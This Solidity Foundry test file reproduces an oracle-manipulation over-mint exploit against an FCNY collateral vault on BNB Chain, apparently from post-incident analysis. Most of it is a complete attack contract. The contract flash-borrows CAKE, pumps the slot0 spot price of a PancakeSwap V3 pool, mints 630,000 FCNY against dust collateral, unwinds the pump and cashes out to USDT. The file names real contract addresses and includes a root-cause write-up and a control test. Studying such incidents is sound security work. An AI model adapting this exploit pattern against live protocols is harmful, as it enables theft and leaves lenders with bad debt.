// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";

// FCNY collateral-oracle over-mint PoC (BNB Chain, 2026-12-16). Offline suite.
//
// Reproduces the over-mint / bad debt end to end on a localhost anvil fork warmed from the archive.
// Every protocol call is a typed call on the real verified BSC contracts in the snapshot: the FCNY
// collateral vault, its slot0-spot CAKE/FAIR price pool, the CAKE/WBNB flash source, and the
// PancakeSwap V3 pools used to unwind. Only setup/control uses cheats (deal / vm.roll / vm.warp to
// skip the real 276-block, 125-second deposit->mint gap); the exploit's price moves are all real swaps.
//
// @KeyInfo - Total Lost : 628,740 FCNY minted against ~0.0000881 FAIR of real collateral (bad debt);
//            attacker realized 16,225.956638 USDT in the first tx across ~8 pools.
// Attacker EOA    : 0x28239096029F24B3C39BeDc527Fec2f211610471
// Vulnerable      : 0x1100A68cf17C6cf8Ebc7699836B1b2Bf0cdD9999 (FCNY vault proxy, impl 0x6eCf4a7C5E74E15A7dB15e0b7c067CD039541294)
// Price pool      : 0xD45ACD0308552bb426dc44a5aA45c7332D676488 (PancakeSwap V3 CAKE/FAIR, slot0 spot)
// FAIR token      : 0xCAc6D8EC6D05fBCb7065edcfb7897a1633993876 (collateral, priced off the pool slot0 spot)
// FCNY token      : 0x87f21bC498337e457C16FA5F89143f8367C34444 (minted stablecoin; vault is its authorized minter)
// Flash source    : 0xAfB2Da14056725E3BA3a30dD846B6BBbd7886c56 (PancakeSwap V3 CAKE/WBNB, flash() of 2000 CAKE)
// First Attack Tx : https://bscscan.com/tx/0xb9c35d1edd15e8ace0b4484a849bbd2af52e29e477ac458e1692137a245119e7 (block 139705306)
// Chain           : BNB Smart Chain, fork at block 139705029 (before the attacker's own collateral deposit)
//
// @Analysis
// The FCNY vault lets a user deposit FAIR as collateral and mint FCNY up to maxMintable(user), where
// maxMintable derives from the borrow limit, which is derived from collateralValueUsd(user).
// collateralValueUsd prices the user's deposited FAIR from the LIVE slot0 spot of the CAKE/FAIR
// PancakeSwap V3 pool (composed with a Chainlink CAKE/USD feed): no TWAP, no deviation guard on the
// collateral leg. 0.0000881 FAIR supports < 1 FCNY at the honest spot, but a CAKE-funded swap that
// pushes the pool spot makes that same dust report a mint capacity of >= 630,000 FCNY. The attacker
// mints 628,740 FCNY against it, sells the FAIR back, and the price reverts, leaving the vault with
// 628,740 FCNY of debt backed by cents of FAIR - the bad debt. Any correct collateral oracle (TWAP or
// deviation-guarded spot) leaves maxMintable unmoved by the pump and mintFCNY reverts NotHealthy.

address constant VAULT = 0x1100A68cf17C6cf8Ebc7699836B1b2Bf0cdD9999;
address constant FAIR_POOL = 0xD45ACD0308552bb426dc44a5aA45c7332D676488; // CAKE/FAIR V3, token0 CAKE, token1 FAIR
address constant FLASH_POOL = 0xAfB2Da14056725E3BA3a30dD846B6BBbd7886c56; // CAKE/WBNB V3, token0 CAKE
address constant CAKE_FCNY = 0x949487233F86e0f71f64bf6e80147a974fe2d6cb; // CAKE/FCNY V3, token0 CAKE, token1 FCNY
address constant CAKE_WBNB = 0x133B3D95bAD5405d14d53473671200e9342896BF; // CAKE/WBNB V3, token0 CAKE, token1 WBNB
address constant WBNB_USDT = 0x6fe9E9de56356F7eDBfcBB29FAB7cd69471a4869; // USDT/WBNB V3, token0 USDT, token1 WBNB

address constant CAKE = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;
address constant FAIR = 0xCAc6D8EC6D05fBCb7065edcfb7897a1633993876;
address constant FCNY = 0x87f21bC498337e457C16FA5F89143f8367C34444;
address constant WBNB_ADDR = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant USDT_ADDR = 0x55d398326f99059fF775485246999027B3197955;

// Exact on-chain swap/mint amounts, reproduced to the wei.
uint256 constant FLASH_CAKE = 2000 ether; // CAKE flash-borrowed from the CAKE/WBNB pool
uint256 constant MINT_1 = 300_000 ether; // mintFCNY call 1
uint256 constant MINT_2 = 300_000 ether; // mintFCNY call 2
uint256 constant MINT_3 = 30_000 ether; // mintFCNY call 3
// The attacker's on-chain FAIR collateral deposit (the vault's entire FAIR balance after block 139705030).
uint256 constant DEPOSIT_FAIR = 88_150_027_578_242; // 0.0000881 FAIR

// PancakeSwap/Uniswap V3 usable price-limit bounds (+/- 1 of the tick-math extremes).
uint160 constant MIN_SQRT = 4_295_128_741;
uint160 constant MAX_SQRT = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;
// The pump pushes the CAKE/FAIR pool spot down to exactly this sqrtPriceX96 (the on-chain target).
uint160 constant PUMP_LIMIT = 80_000_000_000_000_000_000;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IV3Pool {
    function swap(
        address recipient,
        bool zeroForOne,
        int256 amountSpecified,
        uint160 sqrtPriceLimitX96,
        bytes calldata data
    ) external returns (int256 amount0, int256 amount1);
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
    function slot0() external view returns (uint160, int24, uint16, uint16, uint16, uint32, bool);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

interface IFCNYVault {
    function depositCollateral(address token, uint256 amount) external;
    function mintFCNY(
        uint256 amount
    ) external;
    function maxMintable(
        address user
    ) external view returns (uint256);
    function collateralOf(address user, address token) external view returns (uint256);
    function totalCollateral(
        address token
    ) external view returns (uint256);
}

contract FCNY_exp is Test {
    uint256 internal constant FORK_BLOCK = 139_705_029;

    FCNYExploit internal exploit;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        vm.label(VAULT, "FCNY Vault");
        vm.label(FAIR_POOL, "CAKE/FAIR V3 (price pool)");
        vm.label(FLASH_POOL, "CAKE/WBNB V3 (flash source)");
        vm.label(CAKE_FCNY, "CAKE/FCNY V3");
        vm.label(CAKE, "CAKE");
        vm.label(FAIR, "FAIR");
        vm.label(FCNY, "FCNY");
        vm.label(USDT_ADDR, "USDT");
        // A fresh, clean attack contract. No vm.etch: the FAIR collateral cap is empty at this block, so this
        // contract makes its own dust deposit, exactly as the on-chain attacker did from its own address.
        exploit = new FCNYExploit();
    }

    function testExploit() public {
        // Gate / sanity: the attack contract starts empty, the FAIR collateral cap is empty.
        assertEq(IERC20(CAKE).balanceOf(address(exploit)), 0, "attack contract pre-held CAKE");
        assertEq(IERC20(FAIR).balanceOf(address(exploit)), 0, "attack contract pre-held FAIR");
        assertEq(IERC20(FCNY).balanceOf(address(exploit)), 0, "attack contract pre-held FCNY");
        assertEq(IFCNYVault(VAULT).totalCollateral(FAIR), 0, "FAIR collateral cap should be empty before the deposit");
        uint256 fcnySupplyBefore = IERC20(FCNY).totalSupply();

        (uint160 spotBefore,,,,,,) = IV3Pool(FAIR_POOL).slot0();

        // Phase 1: fund only the sub-cent dust collateral buy, then the fresh contract deposits its own FAIR.
        deal(CAKE, address(exploit), 0.01 ether);
        exploit.deposit();

        // Advance by the real on-chain deposit->mint gap (276 blocks / 125 s) to clear the DepositTooRecent guard.
        vm.roll(block.number + 276);
        vm.warp(block.timestamp + 125);

        // Phase 2: the single-tx manipulation, fully self-funded by the 2000 CAKE flash loan.
        exploit.attack();

        uint256 fcnyMinted = exploit.fcnyMintedNet();
        uint256 depositedCollateral = IFCNYVault(VAULT).collateralOf(address(exploit), FAIR);
        uint256 usdtProfit = IERC20(USDT_ADDR).balanceOf(address(exploit));

        emit log_named_decimal_uint("FAIR collateral deposited  ", depositedCollateral, 18);
        emit log_named_decimal_uint("maxMintable at honest spot ", exploit.maxMintableHonest(), 18);
        emit log_named_decimal_uint("pool spot sqrtP before pump", spotBefore, 0);
        emit log_named_decimal_uint("pool spot sqrtP at pump    ", exploit.spotAtPump(), 0);
        emit log_named_decimal_uint("maxMintable at pumped spot ", exploit.maxMintableAtPump(), 18);
        emit log_named_decimal_uint("FCNY minted (net of fee)   ", fcnyMinted, 18);
        emit log_named_decimal_uint("FCNY total supply delta    ", IERC20(FCNY).totalSupply() - fcnySupplyBefore, 18);
        emit log_named_decimal_uint("USDT realized by this PoC  ", usdtProfit, 18);

        // PRIMARY: the exact over-mint / bad debt. The vault minted 628,740 FCNY (net of the 0.2% fee) backed by
        // 0.0000881 FAIR. Both numbers match the on-chain first tx to the wei. That 628,740 FCNY of freshly
        // minted, near-unbacked supply is the bad debt the protocol is left with.
        assertEq(fcnyMinted, 628_740 ether, "net FCNY minted must be exactly 628,740");
        assertEq(IERC20(FCNY).totalSupply() - fcnySupplyBefore, 630_000 ether, "FCNY supply must grow by the gross 630,000 mint");
        assertEq(depositedCollateral, DEPOSIT_FAIR, "the entire mint is backed by only the dust FAIR deposit");

        // The pump is the whole cause: the SAME 0.0000881 FAIR supports < 1 FCNY at the honest spot but
        // >= 630,000 FCNY once the pool spot is pumped - a jump of many orders of magnitude driven only by slot0.
        assertLt(exploit.spotAtPump(), spotBefore, "pump should lower the CAKE/FAIR sqrtPrice");
        assertEq(exploit.spotAtPump(), PUMP_LIMIT, "pump should hit the on-chain target spot");
        assertLt(exploit.maxMintableHonest(), 1 ether, "honest mint capacity for the dust deposit is under 1 FCNY");
        assertGe(exploit.maxMintableAtPump(), 630_000 ether, "pumped maxMintable should cover the 630,000 mint");
        assertGt(exploit.maxMintableAtPump(), exploit.maxMintableHonest() * 1e9, "pump must inflate mint capacity by orders of magnitude");

        // SECONDARY: net-positive, self-funded extraction after repaying the flash loan in full. On-chain the
        // 628,740 FCNY was dumped across ~8 pools for 16,225.956638 USDT; this PoC liquidates through the single
        // CAKE/FCNY pool, so it realizes less, but the realized USDT still dwarfs the sub-cent seed.
        assertGt(usdtProfit, 1 ether, "attack must realize USDT well beyond the sub-cent seed after repaying the flash");
    }

    // Negative control: the SAME deposit of the SAME dust FAIR, the SAME delay wait, but WITHOUT the pump.
    // At the honest spot the dust collateral supports < 1 FCNY, so minting 300,000 FCNY reverts (NotHealthy).
    // This isolates the slot0-spot pump as the sole enabler of the over-mint. Cheat-OK: deal the sub-cent seed.
    function testControl_NoPumpMintReverts() public {
        deal(CAKE, address(exploit), 0.01 ether);
        exploit.deposit();
        vm.roll(block.number + 276);
        vm.warp(block.timestamp + 125);
        // honest mint capacity is essentially zero
        assertLt(exploit.maxMintableHonest(), 1 ether, "honest mint capacity for the dust deposit is under 1 FCNY");
        // without pumping the pool spot, a 300,000 FCNY mint against the dust is unhealthy and must revert
        vm.expectRevert();
        exploit.mintNoPump(MINT_1);
    }
}

contract FCNYExploit {
    uint256 public fcnyMintedNet;
    uint256 public maxMintableHonest;
    uint256 public maxMintableAtPump;
    uint160 public spotAtPump;

    // Phase 1: buy the dust FAIR with the seed CAKE and deposit it as collateral (within the empty cap).
    function deposit() external {
        _v3SwapExactOut(FAIR_POOL, true, DEPOSIT_FAIR, PUMP_LIMIT); // CAKE(token0) -> exact FAIR out
        IERC20(FAIR).approve(VAULT, DEPOSIT_FAIR);
        IFCNYVault(VAULT).depositCollateral(FAIR, DEPOSIT_FAIR);
        maxMintableHonest = IFCNYVault(VAULT).maxMintable(address(this)); // capacity at the honest spot
    }

    // Control helper: attempt to mint WITHOUT pumping the pool spot (must revert NotHealthy).
    function mintNoPump(uint256 amount) external {
        IFCNYVault(VAULT).mintFCNY(amount);
    }

    // Phase 2 entry: borrow 2000 CAKE flash from the real CAKE/WBNB V3 pool, run everything in the callback.
    function attack() external {
        IV3Pool(FLASH_POOL).flash(address(this), FLASH_CAKE, 0, "");
        // After the flash loan is repaid, convert the residual CAKE profit to USDT (CAKE -> WBNB -> USDT),
        // through real pools, so the realized gain is expressed in USDT.
        uint256 cake = IERC20(CAKE).balanceOf(address(this));
        if (cake > 0) {
            _v3SwapExactIn(CAKE_WBNB, true, cake, MIN_SQRT); // CAKE(token0) -> WBNB(token1)
            uint256 wbnb = IERC20(WBNB_ADDR).balanceOf(address(this));
            if (wbnb > 0) _v3SwapExactIn(WBNB_USDT, false, wbnb, MAX_SQRT); // WBNB(token1) -> USDT(token0)
        }
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        require(msg.sender == FLASH_POOL, "flash sender");
        uint256 repay = FLASH_CAKE + fee0; // 2000 + 1 CAKE

        // 1. Pump: swap CAKE -> FAIR on the real price pool, pushing spot down to the on-chain target (8e19).
        _v3SwapExactIn(FAIR_POOL, true, FLASH_CAKE, PUMP_LIMIT); // CAKE(token0) -> FAIR(token1)
        (spotAtPump,,,,,,) = IV3Pool(FAIR_POOL).slot0();
        maxMintableAtPump = IFCNYVault(VAULT).maxMintable(address(this)); // capacity at the pumped spot

        // 2. Mint FCNY against the manipulated collateral valuation, through the real public path (3 calls).
        IFCNYVault(VAULT).mintFCNY(MINT_1);
        IFCNYVault(VAULT).mintFCNY(MINT_2);
        IFCNYVault(VAULT).mintFCNY(MINT_3);
        fcnyMintedNet = IERC20(FCNY).balanceOf(address(this));

        // 3. Unwind the pump: sell the bought FAIR back to the pool. Price reverts; the deposited dust stays locked,
        //    now backing 628,740 FCNY of debt.
        uint256 fair = IERC20(FAIR).balanceOf(address(this));
        _v3SwapExactIn(FAIR_POOL, false, fair, MAX_SQRT); // FAIR(token1) -> CAKE(token0)

        // 4. Sell FCNY -> CAKE on the real CAKE/FCNY pool to cover the flash repayment (surplus is profit).
        uint256 fcny = IERC20(FCNY).balanceOf(address(this));
        _v3SwapExactIn(CAKE_FCNY, false, fcny, MAX_SQRT); // FCNY(token1) -> CAKE(token0)

        // 5. Repay the flash loan in full.
        require(IERC20(CAKE).balanceOf(address(this)) >= repay, "cannot repay flash");
        IERC20(CAKE).transfer(FLASH_POOL, repay);
    }

    function _v3SwapExactIn(address pool, bool zeroForOne, uint256 amountIn, uint160 limit) internal {
        if (amountIn == 0) return;
        IV3Pool(pool).swap(address(this), zeroForOne, int256(amountIn), limit, "");
    }

    function _v3SwapExactOut(address pool, bool zeroForOne, uint256 amountOut, uint160 limit) internal {
        IV3Pool(pool).swap(address(this), zeroForOne, -int256(amountOut), limit, "");
    }

    function uniswapV3SwapCallback(int256 amount0, int256 amount1, bytes calldata) external {
        _pay(amount0, amount1);
    }

    function pancakeV3SwapCallback(int256 amount0, int256 amount1, bytes calldata) external {
        _pay(amount0, amount1);
    }

    function _pay(int256 amount0, int256 amount1) internal {
        if (amount0 > 0) IERC20(IV3Pool(msg.sender).token0()).transfer(msg.sender, uint256(amount0));
        if (amount1 > 0) IERC20(IV3Pool(msg.sender).token1()).transfer(msg.sender, uint256(amount1));
    }
}
